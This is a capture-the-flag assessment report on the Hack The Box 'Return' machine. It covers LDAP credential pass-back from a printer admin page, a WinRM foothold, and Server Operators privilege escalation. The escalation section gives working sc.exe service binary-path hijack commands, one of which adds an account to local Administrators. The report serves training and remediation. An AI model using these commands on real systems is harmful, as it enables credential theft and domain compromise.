# HTB Return - Assessment Report

**Assessment date:** 28 December 2026  
**Platform:** Hack The Box  
**Target:** `10.129.162.54`  
**Hostname:** `printer.return.local`  
**AD domain:** `return.local`  
**Web hostname:** `return.htb`  
**System:** Windows / Active Directory  
**Outcome:** Machine completed by the tester  
**Classification:** Training-lab report

> This report is based on the findings and command history retained from the lab session. Passwords, hashes and flag contents are intentionally excluded. Where the exact terminal evidence was not retained, the report says so instead of presenting a guessed command or result as fact.

---

## 1. Executive summary

The assessment identified a Windows host providing Active Directory services for the `return.local` domain. The exposed services included a printer administration web interface, SMB, LDAP and Kerberos.

The printer administration page disclosed the LDAP bind identity `svc-printer` and allowed the LDAP server address to be changed. This presented an LDAP authentication pass-back opportunity: by directing the application's LDAP connection to an assessor-controlled listener, the configured service-account credentials could be captured.

The discovered account was then used to obtain an authenticated foothold on the host. Post-compromise enumeration identified membership in the built-in **Server Operators** group. The account's service-management rights provided a route to abuse a privileged Windows service and obtain a higher-privileged execution context.

The tester reported completing the machine. The retained session notes confirm the domain-discovery results, LDAP RootDSE data, printer LDAP configuration and SMB observations. The exact service selected for the final escalation and the complete raw output from that step were not retained.

## 2. Scope

| Item | Value |
|---|---|
| In-scope host | `10.129.162.54` |
| Hostname | `printer.return.local` |
| AD DNS domain | `return.local` |
| Web application hostname | `return.htb` |
| Environment | HTB lab |
| Activities | Network and service enumeration, credential discovery, authenticated access and privilege escalation |

The IP address is the value recorded during this lab run. HTB may assign a different address after a reset.

## 3. Methodology

The assessment followed this sequence:

1. Discover exposed services and identify the host's role.
2. Enumerate DNS service records and LDAP RootDSE.
3. Assess SMB access and security configuration.
4. Inspect the printer administration interface and its LDAP settings.
5. Test whether the application could be induced to authenticate to an assessor-controlled LDAP listener.
6. Validate the recovered account against the target's remote-management service.
7. Enumerate the account's domain and local privileges.
8. Assess service permissions and use an authorised service-control path to obtain elevated execution.

## 4. Reconnaissance

### 4.1 Port and service discovery

The following is the reproducible scan workflow. The complete original Nmap output was not retained, so the table below lists only the services supported by the recorded findings.

**Kali / Linux**

```bash
# Discover all TCP ports and save the results.
nmap -Pn -p- -T4 __TARGET_IP__ -oN return-tcp-all.txt

# Identify services and versions on the ports returned by the full scan.
nmap -Pn -sC -sV -p __TCP_PORT_LIST__ __TARGET_IP__ -oN return-services.txt

# Check common UDP services, including DNS.
sudo nmap -Pn -sU -sV -p53 __TARGET_IP__ -oN return-udp.txt
```

| Service | Port | Recorded evidence |
|---|---:|---|
| DNS | UDP 53 | Target answered DNS service-record queries |
| HTTP | TCP 80 | Printer administration interface |
| Kerberos | TCP 88 | Kerberos SRV record resolved to the target host |
| LDAP | TCP 389 | LDAP SRV record and printer configuration identified the service |
| SMB | TCP 445 | SMB enumeration performed |

This is not represented as the complete open-port list. Any additional ports should be copied from the original Nmap output if it is available.

### 4.2 DNS enumeration

The target was queried for the LDAP and Kerberos service records.

```bash
# Locate LDAP on a domain controller.
dig @10.129.162.54 _ldap._tcp.dc._msdcs.return.local SRV

# Locate Kerberos for the domain.
dig @10.129.162.54 _kerberos._tcp.return.local SRV
```

**Observed results**

- LDAP was advertised on `printer.return.local:389`.
- Kerberos was advertised on `printer.return.local:88`.

The DC-specific LDAP record was a strong indicator that the target was acting as a domain controller.

### 4.3 LDAP RootDSE enumeration

An anonymous RootDSE query was successful.

```bash
# Query RootDSE without authenticating to the directory.
ldapsearch -x -H ldap://10.129.162.54 -b '' -s base '(objectClass=*)' namingContexts defaultNamingContext rootDomainNamingContext dnsHostName
```

**Recorded values**

| Attribute | Value |
|---|---|
| `defaultNamingContext` | `DC=return,DC=local` |
| `namingContexts` | `DC=return,DC=local` |
| `dnsHostName` | `printer.return.local` |
| `rootDomainNamingContext` | Consistent with `return.local` |

An unauthenticated subtree search was attempted afterwards. The server returned an LDAP operations error indicating that a successful bind was required.

This established an important distinction: anonymous RootDSE access was permitted, but general directory enumeration required authentication.

### 4.4 SMB enumeration

**Kali / Linux**

```bash
# Attempt to list SMB shares through an anonymous session.
smbclient -L //10.129.162.54/ -N

# Inspect SMB host information and security settings.
nxc smb 10.129.162.54
```

**Recorded observations**

- Anonymous SMB enumeration did not reveal useful shares.
- SMB signing was enabled and required.
- The host reported clock skew of approximately 16 minutes and 56 seconds.

The SMB signing setting was relevant when considering relay attacks. It did not, by itself, prevent normal authenticated SMB access.

### 4.5 HTTP printer administration interface

The web application was accessed using the hostname `return.htb`. This is separate from the AD DNS domain `return.local`.

The printer configuration page exposed these LDAP settings:

| Setting | Value shown |
|---|---|
| LDAP server | `printer.return.local` |
| LDAP port | `389` |
| Bind username | `svc-printer` |
| Bind password | Masked |

The password was not readable directly from the page. The significant finding was that the LDAP server destination could be changed while the application retained its configured bind identity.

## 5. Initial access - LDAP credential pass-back

### 5.1 Weakness

The printer administration interface allowed the configured LDAP server address to be changed. When the application performed its LDAP connection/test operation, it attempted to authenticate using the configured bind account.

Redirecting that connection to an assessor-controlled listener could expose the bind attempt. This is an LDAP credential pass-back issue: the application sends its own configured authentication material to an endpoint selected through the management interface.

### 5.2 Validation workflow

**Kali / Linux**

```bash
# Listen for the printer application's LDAP connection.
# Use the VPN/interface address reachable from the target in the web configuration.
sudo nc -lvnp 389
```

In the printer administration interface:

1. Record the original LDAP server setting.
2. Replace the LDAP server address with the assessor's reachable lab/VPN IP.
3. Keep the LDAP port aligned with the listener.
4. Use the application's normal test/update action to initiate its LDAP connection.
5. Review the data received by the listener and identify the bind account.

The recovered password is deliberately redacted and must not be committed to the repository.

### 5.3 Credential validation and foothold

The bind identity identified in the application was `svc-printer`. A recovered LDAP bind password must be validated separately; a service-account name or a successful LDAP bind does not automatically prove that WinRM access is allowed.

**Kali / Linux - validation example**

```bash
# Validate the recovered account against WinRM.
nxc winrm __TARGET_IP__ -d return.local -u svc-printer -p '__REDACTED_PASSWORD__'

# Request a remote PowerShell session if the account is authorised for WinRM.
evil-winrm -i __TARGET_IP__ -u svc-printer -p '__REDACTED_PASSWORD__'
```

The password is shown as a placeholder. Do not replace it in the public report with the recovered value.

### 5.4 Post-authentication checks

After obtaining a Windows session, establish the current execution context.

**Windows PowerShell / Evil-WinRM**

```powershell
# Confirm the current identity.
whoami

# Display the current token's groups and privileges.
whoami /all

# Display the host name.
hostname

# Query the domain account and its group membership.
net user svc-printer /domain
```

The service account's membership in **Server Operators** was the important privilege-escalation lead.

## 6. Privilege escalation - Server Operators and service control

### 6.1 Finding

The compromised account was identified as a member of the built-in **Server Operators** group.

Server Operators is a privileged group with service-management capabilities. The precise rights available depend on the target service's security descriptor. Membership should therefore lead to service-by-service permission checks rather than an assumption that every service can be modified.

### 6.2 Service enumeration

**PowerShell**

```powershell
# List service names, run-as accounts, state and executable paths.
Get-CimInstance Win32_Service |
    Select-Object Name,StartName,State,PathName

# Inspect a candidate service's configuration.
sc.exe qc __SERVICE_NAME__

# Inspect the service security descriptor.
sc.exe sdshow __SERVICE_NAME__
```

**CMD.exe**

```cmd
REM List all services and their current state.
sc.exe query state= all

REM Inspect a candidate service's configuration.
sc.exe qc __SERVICE_NAME__

REM Display the candidate service's security descriptor.
sc.exe sdshow __SERVICE_NAME__
```

Before using a service as an escalation path, verify that:

- It runs as `LocalSystem` or another privileged account.
- The current principal has effective permission to change the service configuration.
- The current principal can start/stop the service or otherwise cause the changed action to execute.
- The service can be modified without relying on an assumption based only on group membership.

### 6.3 Service configuration abuse

The escalation path involved the service-control permissions available to the compromised account. The exact service name selected during this run was not retained in the session notes. It is intentionally represented below as a placeholder rather than guessed.

**CMD.exe - lab command template**

```cmd
REM Record the original configuration before making any change.
sc.exe qc __SERVICE_NAME__

REM In an authorised lab, point the service at the approved proof-of-execution binary.
sc.exe config __SERVICE_NAME__ binPath= "__APPROVED_LAB_PAYLOAD_PATH__"

REM Restart the selected service to test the changed configuration.
sc.exe stop __SERVICE_NAME__
sc.exe start __SERVICE_NAME__
```

The space after `binPath=` is required by `sc.exe` syntax. The service name and binary path must be replaced with the values confirmed during the actual lab run. This block documents the technique; it is not claimed to be the exact command history.

### 6.4 Verification

A successful service start does not by itself prove privileged code execution. Verify the identity in the resulting session:

```cmd
REM Confirm the account represented by the current process.
whoami

REM Review the current token.
whoami /all
```

The tester reported completing the machine. The final privileged `whoami` output and the exact service-control transcript were not retained in the notes available for this report.

## 7. Findings

### F-01 - LDAP credential disclosure through the printer administration interface

**Severity:** High  
**Affected component:** Printer administration web application / LDAP bind configuration  
**Category:** Credential exposure and authentication redirection

**Description**

The printer administration interface exposed the LDAP bind username and permitted the LDAP destination to be modified. An attacker able to access this interface could redirect the application's LDAP connection to an attacker-controlled endpoint and capture the bind authentication material when it was sent using an observable authentication method.

**Impact**

The exposed service-account credential could permit authenticated access to LDAP or other services if the account had sufficient privileges or the credential was reused elsewhere. The actual impact depends on the account's permissions and the services accepting the credential.

**Evidence**

- The LDAP server field contained `printer.return.local`.
- The configured port was `389`.
- The bind username was `svc-printer`.
- The password was masked in the interface.
- Anonymous RootDSE enumeration succeeded, while anonymous subtree enumeration required a bind.
- The tester reported completing the machine using the resulting access path.

**Remediation**

1. Restrict the printer administration interface to authorised administrative hosts and users.
2. Prevent arbitrary user-controlled LDAP destination changes; use a fixed allowlist of approved directory servers.
3. Use LDAPS or StartTLS with certificate validation to protect credentials in transit.
4. Use a dedicated, least-privileged LDAP bind account.
5. Rotate the exposed credential and check whether it has been reused by other services.
6. Monitor LDAP binds from unexpected source addresses.

### F-02 - Excessive service-management privileges permitted privileged service abuse

**Severity:** Critical if the affected host is the domain controller; otherwise High  
**Affected component:** Server Operators membership and Windows service permissions  
**Category:** Excessive privilege / local privilege escalation

**Description**

The compromised service account was a member of Server Operators. The account's service-management permissions provided a route to reconfigure a service that executes under a privileged security context. If a principal can modify a LocalSystem service's executable configuration and trigger the service, it can cross the local privilege boundary.

**Impact**

Successful abuse can provide LocalSystem execution on the affected host. The target advertised DC-specific LDAP and Kerberos records, so compromise of its LocalSystem context has serious consequences for the Active Directory domain.

**Evidence**

- The foothold account was `svc-printer`.
- Post-compromise enumeration identified Server Operators membership.
- The tester reported completing the machine through service-control privilege escalation.
- The exact service name, service DACL and final command output were not preserved in the report source notes.

**Remediation**

1. Remove unnecessary accounts from Server Operators and other delegated administrative groups.
2. Review service security descriptors and restrict service configuration rights to trusted administrators.
3. Ensure service accounts cannot modify executable paths for privileged services.
4. Run services under dedicated least-privileged identities wherever possible.
5. Monitor service configuration changes, unexpected service restarts and privileged process creation.
6. Audit membership changes to Server Operators and other privileged groups.

## 8. Key observations and lessons

- Anonymous RootDSE access does not mean anonymous access to the entire directory.
- DNS SRV records provided a reliable way to confirm the LDAP and Kerberos service locations.
- The masked password on the printer page was not the only useful information. The ability to change the LDAP destination exposed the authentication flow.
- Mail, LDAP bind and Windows logon identities must not be treated as interchangeable without validation.
- A service account can have unexpectedly powerful group membership. Always enumerate its token and domain group membership after obtaining a foothold.
- Server Operators membership is a lead; verify effective permissions on the specific service.
- SMB signing requirements are relevant to relay, but do not prevent ordinary authenticated SMB sessions.
- Record the service name, original configuration, service DACL and final token whenever investigating service-control escalation.

## 9. Evidence register

The following evidence should be retained in private lab notes, with secrets redacted before any report is committed:

| ID | Evidence | Status in retained notes |
|---|---|---|
| E-01 | Full TCP/UDP Nmap output | Not retained |
| E-02 | DNS LDAP and Kerberos SRV results | Findings retained |
| E-03 | LDAP RootDSE output | Key values retained |
| E-04 | Anonymous LDAP subtree-search error | Finding retained |
| E-05 | SMB anonymous-share and signing results | Findings retained |
| E-06 | Printer LDAP configuration | Key values retained |
| E-07 | LDAP bind capture | Credential intentionally omitted; raw output not retained |
| E-08 | WinRM authentication and session output | Not retained |
| E-09 | Server Operators membership output | Finding retained |
| E-10 | Exact service configuration and DACL | Not retained |
| E-11 | Final privileged identity output | Completion reported; raw output not retained |

## 10. Limitations

This report was reconstructed from the findings and commands preserved in the conversation. It is not based on a complete terminal transcript. The following details have deliberately not been fabricated:

- Complete open-port list and raw Nmap output.
- Recovered service-account password.
- Exact WinRM authentication output.
- Exact service name used during privilege escalation.
- Full service security descriptor and exact configuration command.
- Final privileged `whoami` output and flag contents.

The machine completion was reported by the tester. Add the missing sanitised terminal evidence if it is available locally. Do not add passwords, hashes, tokens or flag values to the public repository.

## 11. References

- [Microsoft - Active Directory Domain Services](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/virtual-dc/active-directory-domain-services-overview)
- [Microsoft - Service security and access rights](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)
- [Microsoft - sc.exe config](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/sc-config)
- [Microsoft - Windows Remote Management](https://learn.microsoft.com/en-us/windows/win32/winrm/portal)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [NetExec documentation](https://www.netexec.wiki/)


---

## 12. Supporting technical detail

The details below supplement the retained lab notes with corroborated technical references where the original terminal transcript was incomplete. They explain common Return service configurations and exploitation variants; they are **not a claim that every command below was executed during this specific lab run**.

### 12.1 Expanded service fingerprint

Public Return scans commonly report the following Windows/AD service set:

| Port | Service | Why it matters |
|---:|---|---|
| 53 | DNS | Domain resolution and SRV discovery |
| 80 | IIS 10 / Printer Admin Panel | Exposed printer LDAP settings |
| 88 | Kerberos | Domain authentication |
| 135 | MSRPC | RPC endpoint mapper |
| 139 | NetBIOS session | Legacy SMB |
| 389 | LDAP | Active Directory LDAP and printer bind target |
| 445 | SMB | Shares and host enumeration |
| 464 | Kerberos password-change service | Domain password operations |
| 593 | RPC over HTTP | Windows RPC endpoint |
| 636 | LDAPS | LDAP over TLS |
| 3268 | Global Catalog LDAP | Forest-wide directory queries |
| 3269 | Global Catalog over TLS | TLS-protected Global Catalog |
| 5985 | WinRM | Remote PowerShell access |
| 9389 | Active Directory Web Services | AD management endpoint |

Dynamic RPC ports and 47001 may also appear depending on scan range and host configuration. The exact port list for the user's instance should be taken from the original scan output if available.

### 12.2 Printer settings page and credential pass-back

Public technical reports identify the settings endpoint as `/settings.php`. The page was accessible without an application login and showed:

- LDAP server address: `printer.return.local`
- LDAP port: `389`
- Bind account: `svc-printer`
- Stored password: masked

The form allowed the LDAP destination to be changed. The listener had to be started before submitting the page.

**Kali / Linux - listener**

```bash
# Listen for the target's LDAP bind after redirecting the printer's LDAP destination.
sudo nc -lvnp 389
```

**Web application actions**

1. Change only the LDAP server field to the assessor's VPN-reachable IP.
2. Leave the port at 389 and retain the configured bind username/password.
3. Submit the form with the listener already running.
4. Inspect the connection data and identify the bind account.

The documented capture identifies the domain account as `return\\svc-printer`. The password is intentionally omitted here.

The reason the technique works in the commonly documented configuration is that the printer sends an LDAP simple bind over ordinary LDAP. Simple-bind credentials are not protected by transport encryption unless LDAP is protected with TLS. The security issue is the unauthenticated ability to redirect the application to an arbitrary LDAP endpoint.

### 12.3 WinRM foothold

The public Return attack path uses the recovered `svc-printer` credential against WinRM on TCP 5985.

```bash
# Validate the recovered account against WinRM.
nxc winrm __TARGET_IP__ -d return.local -u svc-printer -p '__REDACTED_PASSWORD__'

# Establish a PowerShell session if authentication and remote logon are accepted.
evil-winrm -i __TARGET_IP__ -u svc-printer -p '__REDACTED_PASSWORD__'
```

The credential must be kept out of public notes. The session should be verified before proceeding:

```powershell
# Identify the current account.
whoami

# Inspect the current token's groups and privileges.
whoami /all

# Inspect the domain user's group memberships.
net user svc-printer /domain
```

### 12.4 Why Server Operators mattered

Microsoft documents that Server Operators is a built-in group present on domain controllers. Its documented capabilities include interactive logon, creating/deleting network shares, starting/stopping services, backup/restore operations, disk formatting and shutdown. Microsoft also states that members can change binaries installed on domain controllers. See [Microsoft's Server Operators documentation](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups).

In the Return scenario, the key practical ability was service administration. The precise permission to change a service's binary path is enforced by that service's security descriptor. Therefore, enumerate the individual service and verify its permissions instead of assuming that membership automatically permits modification of every service.

Public reference output for `svc-printer` also shows membership in:

- `BUILTIN\\Server Operators`
- `BUILTIN\\Print Operators`
- `BUILTIN\\Remote Management Users`

The same references show enabled privileges including `SeBackupPrivilege`, `SeRestorePrivilege` and `SeLoadDriverPrivilege`. These are useful enumeration leads, but the service-control path is the documented route to full compromise in the common Return walkthroughs.

### 12.5 VSS service binary-path hijack

The most detailed current public walkthroughs use the **Volume Shadow Copy (VSS)** service. The reported configuration is:

| Property | Value in public reference |
|---|---|
| Service name | `VSS` |
| Original binary | `C:\\Windows\\system32\\vssvc.exe` |
| Service account | `LocalSystem` |
| Start type | Demand start |

The method is:

1. Build or obtain an authorised Windows proof-of-execution executable for the lab.
2. Upload it to a directory writable by `svc-printer`.
3. Confirm that VSS runs as LocalSystem with `sc.exe qc VSS`.
4. Confirm service configuration/start/stop rights with the service security descriptor and observed access.
5. Change the VSS binary path to the uploaded executable.
6. Start the service and verify the returned security context.

**Evil-WinRM / PowerShell - reference command sequence**

```powershell
# Upload a lab-built executable from Kali to the current remote directory.
upload __LOCAL_PAYLOAD_PATH__

# Confirm the VSS service runs as LocalSystem.
sc.exe qc VSS

# Change the service's configured executable path.
sc.exe config VSS binpath= "C:\\Users\\svc-printer\\Desktop\\__PAYLOAD_NAME__.exe"

# Start the service to trigger the configured executable.
sc.exe start VSS
```

Use a listener on Kali that matches the callback settings embedded in the lab payload.

**Why `sc.exe` matters in PowerShell:** `sc` is an alias for `Set-Content` in Windows PowerShell. Use `sc.exe` to call the Service Control utility.

**Service error 1053:** A normal executable or reverse shell does not implement the Service Control Manager protocol. The process can be launched while the service manager waits for a service-ready response and eventually times out. Check the listener and verify `whoami`; do not interpret error 1053 alone as proof that nothing executed.

### 12.6 Alternate VSS command-execution variant

A separate 2026 public report documents changing the VSS binary path to a one-off command that adds `svc-printer` to the local Administrators group:

```cmd
REM Reference variant: make VSS execute a command that adds svc-printer to local Administrators.
sc.exe config VSS binPath= "C:\\Windows\\System32\\cmd.exe /c net localgroup Administrators svc-printer /add"

REM Trigger the configured command.
sc.exe start VSS

REM Verify the group membership change.
net localgroup Administrators
```

The service may report error 1053 because the command is not a service process, even though the command already ran. If this approach is used, reconnect and verify local Administrators membership. This produces a local-administrator session, which should not be described as a direct SYSTEM shell unless `whoami` actually reports `NT AUTHORITY\\SYSTEM`.

### 12.7 VMTools service variant

Some older Return walkthroughs use the `VMTools` service instead of VSS. This is a service-selection variation, not a reason to assume the same service exists or is writable on another machine. Confirm the service name, run-as identity, current binary path and effective access rights on the target instance before making changes.

### 12.8 Public-source cross-check

The following sources were consulted to complete this technical reconstruction:

- [Pencer - Walk-through of Return from HackTheBox](https://pencer.io/ctf/ctf-htb-return/) - printer LDAP redirection, service-account credential capture, WinRM and Server Operators.
- [Hacking Articles - Return HackTheBox Walkthrough](https://www.hackingarticles.in/return-hackthebox-walkthrough/) - service enumeration and a VMTools service variant.
- [Idan.Lab - Return](https://idanlab.dev/hackthebox/easy/return/) - detailed 2026 technical report covering the service privilege inventory, VSS LocalSystem configuration, binary-path change and error 1053 behaviour.
- [Emmanuel Wiseman - HTB Return: From a Printer Configuration to Local Administrator](https://emmanuelwiseman.medium.com/htb-return-from-a-printer-configuration-to-local-administrator-ca76525c3ff4) - November 2026 assessment-style report documenting the VSS local-administrator command-execution variant.
- [xihacks - Return](https://www.xihacks.com/post/return) - later 2026 summary of LDAP pass-back and service-control escalation.
- [Microsoft - Active Directory security groups](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) - authoritative description of Server Operators.

The service names and exact scan results differ between published reports. This addendum records the publicly documented variants; it does not replace the user's own terminal evidence or prove which service the user selected during the completed run.
